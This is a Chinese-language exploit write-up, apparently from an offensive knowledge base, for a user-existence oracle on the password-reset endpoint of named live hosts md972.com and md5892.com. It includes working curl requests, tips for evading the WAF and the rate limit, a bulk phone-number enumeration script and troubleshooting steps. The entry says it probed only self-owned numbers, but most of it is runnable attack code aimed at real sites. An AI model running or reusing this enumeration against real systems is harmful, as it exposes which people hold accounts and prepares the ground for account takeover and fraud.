# md972/md5892 /actForPhone/forgetPwd：`code[]` 数组型参数 → 用户存在性二元分叉 oracle（且无节流）

## 0. 一句话

把找回密码接口的 `code` 传成数组：**已注册号在 `empty($cus_row)` 之后崩 500，未注册号在 `empty` 门返回 200/85B**——
零凭据、无验证码、无限流的用户存在性预言机；且崩溃早于 `$redis->incr($failKey)`，6 发连打也不触发「错误次数过多」。

## 1. 前置条件

- 目标为 ThinkPHP 5.1 站点，`app_debug=true`（500 会渲染完整调试页，`[8] ErrorException in Customer.php line 352`）。
- 零凭据：不需要账号、Cookie、token、短信验证码、图形码。
- **必须带 SNI 直连**：`curl -sk --noproxy '*' --resolve <host>:<port>:<origin_ip>`。
  - python 裸 socket / 不带 SNI 会回 `TLSV1_ALERT_INTERNAL_ERROR` → 假阴性。
  - 走 CDN / 记录代理可能被改写 500 或 challenge → 假阴性。
- 浏览器 / H5 移动端 UA（本实例用 iPhone UA），串行 ≥3.2s（低于该节奏易吃 WAF）。
- `new_password` **≥30 字符**：32 位 md5 hex 最稳。否则先撞 97B「密码需要数字与字母组成」的强度门，
  根本走不到 `code` 比较这一行（这是最常见的「打不出分叉」原因）。
- 严禁参数中出现单引号（WAF 直接 403 / 304B「403 Forbidden By WAF」）。

## 2. 请求模板（两发定型）

```bash
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'
B='https://md972.com:9928'
R='--resolve md972.com:9928:20.189.122.89'
PW='7cc96b418518b9177864c3acd38c1b5b'   # 任意 32 位 hex，仅用于跳过长度/强度门

# A) 已注册号（用自建号池的号）→ 期望 500
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/forgetPwd" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=<KNOWN_REGISTERED_MSISDN>&new_password=$PW&code%5B%5D=1234" \
  -o exists.body -w '%{http_code} %{size_download}\n'

# B) 未注册号（自造的保留号段）→ 期望 200 / 85B
curl -sk --noproxy '*' $R -A "$UA" -X POST "$B/actForPhone/forgetPwd" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=<KNOWN_UNREGISTERED_MSISDN>&new_password=$PW&code%5B%5D=1234" \
  -o absent.body -w '%{http_code} %{size_download}\n'
```

## 3. 判据

| 分支 | 状态码 | 长度 | 特征 |
|---|---|---|---|
| **已注册**（越过了存在性门） | `500` | ~34740 B（34730~34760 随机噪声） | `<h2>[8] ErrorException in Customer.php line 352</h2>` + `<h1>Array to string conversion</h1>` |
| **未注册**（在 empty 门返回） | `200` | **85 B** | `{"status":"_0001","message":"验证码错误或已失效"}`，md5 前 12 位 `cc4cfadbb8c5` |
| 参数更早的 empty 门 | `200` | 55 B | `{"status":"_0001","message":"参数错误"}`（`name` 为空时，形状可区分） |
| 撞密码强度门 | `200` | 97 B | `{"status":"_0001","message":"密码需要数字与字母组成"}` → `new_password` 不够长/不够强，**不是**判据 |

**只认 500/34.7KB vs 200/85B 这一对**；其它长度一律 `UNKNOWN`，不要当结论。
`code[]` 的下标值（`code[0]=`、`code[1]=`、`code[]=`）不影响结果，随便填。

## 4. 源码级机理（同一 500 调试页回吐的 Customer.php 310-360 窗口）

```php
if ($failNum >= 5) { return 85B「验证码错误次数过多，请10分钟后再试」; }
// 不暴露用户是否存在，统一返回"验证码错误或已失效"
if(empty($cus_row)){ return 85B「验证码错误或已失效」; }        // ← 未注册号在此 return
$mem_code = $redis->get($codeKey);
if($mem_code === false || (string)$mem_code !== (string)$code){  // ← 352 行：(string)$code 对 array 抛错
    $redis->incr($failKey); $redis->expire($failKey, 600);
    return 85B「验证码错误或已失效」;
}
```

三点结论：
1. `(string)$code` 位于 `empty($cus_row)` **之后** ⇒ 存在号越过门、在 352 行崩；不存在号永不执行到 352 行。
2. 这段代码本身是**正确的**「不暴露用户存在性」写法（统一文案），但因为数组类型没校验，被 debug 页把语义泄露了。
3. 崩溃发生在 `$redis->incr($failKey)` **之前**（异常在 if 的条件求值阶段抛出）⇒ `$failKey` 永不累加，5 次/600s 的节流对本信道完全无效。

## 5. 形状无关性 / 阴性对照（排除「数组本身导致 500」）

| 形状 | 回包 | 说明 |
|---|---|---|
| `code[]=1234`（存在号） | 500 / ~34740B / line 352 | 主判据 |
| `code={"a":"1"}` JSON 对象（存在号） | 500 / ~34098B | 同样是 array→string，长度略不同 |
| `code[a]=1` 关联数组（存在号） | 500 / ~34759B | 同上 |
| `code[]=1234`（**不存在的号**） | **200 / 85B** | 关键反证：数组本身不会导致 500 |
| `name=probe1346`（昵称形态、库内无此 nick_name） | 200 / 85B | 走 `getUserByName` 查不到即 empty 门 |
| `name=`（空）+ `code[]` | 200 / 55B「参数错误」 | 更早的 empty 门，形状可区分 |

⇒ 分叉由 `$cus_row` 是否为空决定，不由参数类型本身决定。这也是判断「打对了没有」的自证方法：
**先用同一个 `code[]` 打一个已知不存在号，必须得到 85B，否则你根本没走到这条路径。**

## 6. 限流绕过（本条相对既有 sendPC 预言机的核心增量）

同一存在号连发 6 次（`code[]=1..6`，间隔 3.2s）：

```
R1 500 34731   R2 500 34731   R3 500 34731
R4 500 34730   R5 500 34730   R6 500 34731
```

6 发全部 500，从未出现「验证码错误次数过多，请10分钟后再试」。

对比：同站 `POST /actForPhone/sendPC`（`name=<msisdn>&action=1`）的存在性判定受
`config('app.phone_limit_num')=5` / 600s 严格限流，连发即撞 86B「请求繁忙,请稍后」。
⇒ **本 oracle 无节流，枚举吞吐远高于 sendPC 双向预言机**（后者还受短信通道与真实发码成本约束）。

## 7. 双宿主 / 同后端

```bash
# 同后端对照宿主（同 member 后端，端口不同）
curl -sk --noproxy '*' -A "$UA" -X POST 'https://md5892.com:8072/actForPhone/forgetPwd' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "name=<KNOWN_REGISTERED_MSISDN>&new_password=$PW&code%5B%5D=1234" \
  -o md5892.body -w '%{http_code} %{size_download}\n'
# → HTTP 500 / ~34741B / [8] ErrorException in Customer.php line 352
```

两宿主同形状同语义 ⇒ 证明是同一套 `proxy_api` 后端，排除单点伪影。
若 md972 打不通（CDN / WAF / 证书），优先切 md5892 的端口。

## 8. 批量枚举脚本（每号一发，串行）

```bash
#!/usr/bin/env bash
# 用法: bash forgetpwd_enum.sh 139xxxxxxxx 139yyyyyyyy ...   或   bash forgetpwd_enum.sh -f numbers.txt
# 只对自建号池/自有号段使用；输出 TSV: msisdn  http_code  len  verdict
set -u
HOST='md972.com'; PORT='9928'; IP='20.189.122.89'
UA='Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1'
PW='7cc96b418518b9177864c3acd38c1b5b'   # 任意 32 位 hex
GAP=3.2
OUT=./enum_result.tsv; BODIES=./bodies
mkdir -p "$BODIES"; : > "$OUT"

NUMBERS=()
if [ "${1:-}" = "-f" ]; then mapfile -t NUMBERS < "$2"; else NUMBERS=("$@"); fi

printf 'msisdn\thttp_code\tlen\tverdict\n' >> "$OUT"
for n in "${NUMBERS[@]}"; do
  read -r code len < <(curl -sk --noproxy '*' --resolve "$HOST:$PORT:$IP" -A "$UA" \
      -X POST "https://$HOST:$PORT/actForPhone/forgetPwd" \
      -H 'Content-Type: application/x-www-form-urlencoded' \
      --data "name=$n&new_password=$PW&code%5B%5D=1234" \
      -o "$BODIES/$n.body" -w '%{http_code} %{size_download}')
  if   [ "$code" = "500" ] && [ "$len" -gt 30000 ]; then v=EXISTS
  elif [ "$code" = "200" ] && [ "$len" -lt 200  ]; then v=NOT_EXISTS
  else v=UNKNOWN; fi
  printf '%s\t%s\t%s\t%s\n' "$n" "$code" "$len" "$v" | tee -a "$OUT"
  sleep "$GAP"
done
```

校准步骤（必做）：先把 1 个已知注册号 + 2 个已知不存在号跑一遍，确认 EXISTS/NOT_EXISTS 都对，
再放量。`UNKNOWN` 出现就停下来查 §10，不要硬跑。

## 9. 与其它信道的交叉口径（互证 oracle 语义）

- 同号 `13900013471`：本 oracle → 500（判存在）；`sendPC action=1` → 67B「该用户已存在」（判存在）—— 一致。
- 同号 `13900013477`：本 oracle → 85B（判不存在）；`sendPC` → 83B「发送成功」= 未注册 —— 一致。
- 与 kb#1326（`/actForPhone/login` 77B/69B 分叉）互为独立信道：两条同时绿再下"存在"结论更稳。

## 10. 失败时的常见原因（按命中顺序排查）

| 现象 | 原因 / 处置 |
|---|---|
| 200 / 97B「密码需要数字与字母组成」 | `new_password` 未过强度门（<30 字符 / 缺数字字母）。换 32 位 md5 hex |
| 200 / 55B「参数错误」 | `name` 为空或未被解析；确认 `--data` 用 `&` 正确拼接、URL-encode |
| 两个号都 500 / 或都 200 | ① 你打的两个号都存在/都不存在（换已知样本）；② app_debug 已关（500 变统一友好页）；③ 走代理/无 SNI 得到网关错误页 |
| 500 但体积 >40KB / 报错文件不是 Customer.php:352 | app_debug 窗口落到别的读点（例如 `new_password[]`→319 行、`name[]`→Builder.php），说明参数形状写错；见 kb#526 |
| `TLSV1_ALERT_INTERNAL_ERROR` / 连接被重置 | 无 SNI 或未 `--noproxy '*'`；改用 curl + `--resolve` |
| 403 / 304B「403 Forbidden By WAF」 | 参数含单引号，或频率过高；改为纯数字/hex 并放慢到 ≥3.2s |
| 200 / 86B「请求繁忙,请稍后」 | 你打的是 sendPC（有 5次/600s 限流），不是 forgetPwd |
| 大量 UNKNOWN 且长度飘 | 目标做了随机化/改版；先单发 dump body 看结构，别继续跑 |

## 11. 与既有 KB 条目的边界（避免重复入库）

- **kb#526**（ThinkPHP app_debug 数组参数源码窗）：记录的是 `new_password[]` → Customer.php:319、
  `name[]` → Builder.php:374 这类「对所有号都 500」的源码泄露触发点；本条用的是 `code[]`，
  且**分叉语义依赖于账号是否注册**，是新的利用面（存在性预言机），不是同一条。
- **kb#1345**（sendPC 回码 + forgetPwd 重置链）：其 §9.4 明确「forgetPwd 未跑通，10 发全 97B 强度门」。
  本条补上了该缺口的关键前提：**`new_password` 需 ≥30 字符（32 位 md5 hex）才能越过强度门**，
  越过之后才到 `code` 比较（再由 `code[]` 造出分叉）。下游「携正确 code 重置口令」属 kb#1345 的链条。
- **kb#1326**（login 77B/69B 枚举）：另一条独立信道，可交叉验证。

## 12. 实测环境记录（2026-11-10）

- 执行机：Linux，curl 8.18.0；`--noproxy '*' --resolve md972.com:9928:20.189.122.89`（带 SNI），
  iPhone H5 UA，串行 ≥3.2s，共 56 发；逐发原始回执与汇总落盘
  `/root/artex/data/tasks/196/i69989/bodies/*.body` + `results.tsv`（file/len/md5_12）。
- 存在号（自建号池 `1390001346x`）→ 500 / 34740B / `Customer.php line 352` / `Array to string conversion`。
- 不存在号 `19900000001`、`19900000002`、`19999999999`、`13900013477` → 200 / 85B / md5 `cc4cfadbb8c5`（四发同长同 md5）。
- 6 连发（存在号，`code[]=1..6`）→ 全 500，34730~34731B，无「错误次数过多」。
- 双宿主：`md5892.com:8072` 同形状 → 500 / 34741B / 同窗口。
- 阴性对照：JSON 数组 500/34098B、关联数组 500/34759B、昵称形态 200/85B、空 name 200/55B。

## 13. 红线

只读 POST 击发异常，未注册、未登录、未提交提现单、未 UPDATE/INSERT。
存在性判定只使用自建号池与保留测试号段，未批量扫描真实号段、未触碰任何 PII 与真实资金/订单。